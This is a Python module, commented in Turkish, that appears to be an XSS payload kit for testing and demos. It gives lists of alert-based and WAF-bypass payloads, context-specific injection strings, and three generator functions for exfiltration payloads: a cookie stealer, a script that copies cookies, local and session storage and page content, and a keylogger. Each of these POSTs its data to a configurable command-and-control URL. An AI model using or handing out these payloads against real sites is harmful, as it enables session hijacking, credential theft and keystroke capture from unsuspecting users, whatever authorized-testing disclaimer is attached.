"""
Örnek XSS Payloads - Test ve Demo Amaçlı

⚠️  Bu payload'lar sadece yetkili test ortamlarında kullanılmalıdır!
"""

# ============================================================================
# BASİT DETECTION PAYLOADS
# ============================================================================

BASIC_PAYLOADS = [
    # Temel alert
    "<script>alert('XSS')</script>",
    "<script>alert(1)</script>",
    
    # Image tag
    "<img src=x onerror=alert('XSS')>",
    "<img src=x onerror=alert(1)>",
    
    # SVG
    "<svg/onload=alert('XSS')>",
    "<svg onload=alert(1)>",
    
    # Input
    "<input onfocus=alert('XSS') autofocus>",
    
    # Body
    "<body onload=alert('XSS')>",
]

# ============================================================================
# OBFUSCATED PAYLOADS (WAF Bypass)
# ============================================================================

OBFUSCATED_PAYLOADS = [
    # Case variation
    "<ScRiPt>alert('XSS')</sCrIpT>",
    
    # Encoding
    "<script>alert(String.fromCharCode(88,83,83))</script>",
    
    # Comment injection
    "<script>/**/alert('XSS')/**/</script>",
    
    # Null byte
    "<script>alert('XSS')\x00</script>",
    
    # Unicode
    "<script>\\u0061lert('XSS')</script>",
]

# ============================================================================
# DATA EXFILTRATION PAYLOADS
# ============================================================================

def get_cookie_stealer(c2_url="http://localhost:8080/exfil"):
    """Cookie çalan payload"""
    return f"""
<script>
fetch('{c2_url}', {{
    method: 'POST',
    body: JSON.stringify({{
        cookies: document.cookie,
        url: location.href
    }})
}});
</script>
    """.strip()

def get_full_exfiltration(c2_url="http://localhost:8080/exfil"):
    """Tam veri sızdırma payload'u"""
    return f"""
<script>
(function(){{
    var data = {{
        cookies: document.cookie,
        localStorage: JSON.stringify(localStorage),
        sessionStorage: JSON.stringify(sessionStorage),
        url: location.href,
        dom: document.body.innerHTML.substring(0, 1000)
    }};
    fetch('{c2_url}', {{
        method: 'POST',
        headers: {{'Content-Type': 'application/json'}},
        body: JSON.stringify(data)
    }});
}})();
</script>
    """.strip()

def get_keylogger(c2_url="http://localhost:8080/exfil"):
    """Keylogger payload"""
    return f"""
<script>
var keys=[];
document.onkeypress=function(e){{
    keys.push(e.key);
    if(keys.length>10){{
        fetch('{c2_url}',{{method:'POST',body:JSON.stringify(keys)}});
        keys=[];
    }}
}};
</script>
    """.strip()

# ============================================================================
# CONTEXT-SPECIFIC PAYLOADS
# ============================================================================

HTML_CONTEXT = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
]

ATTRIBUTE_CONTEXT = [
    "' onload='alert(1)",
    "\" autofocus onfocus=alert(1) x=\"",
]

JAVASCRIPT_CONTEXT = [
    "';alert('XSS');//",
    "\";alert('XSS');//",
]

URL_CONTEXT = [
    "javascript:alert('XSS')",
    "data:text/html,<script>alert('XSS')</script>",
]
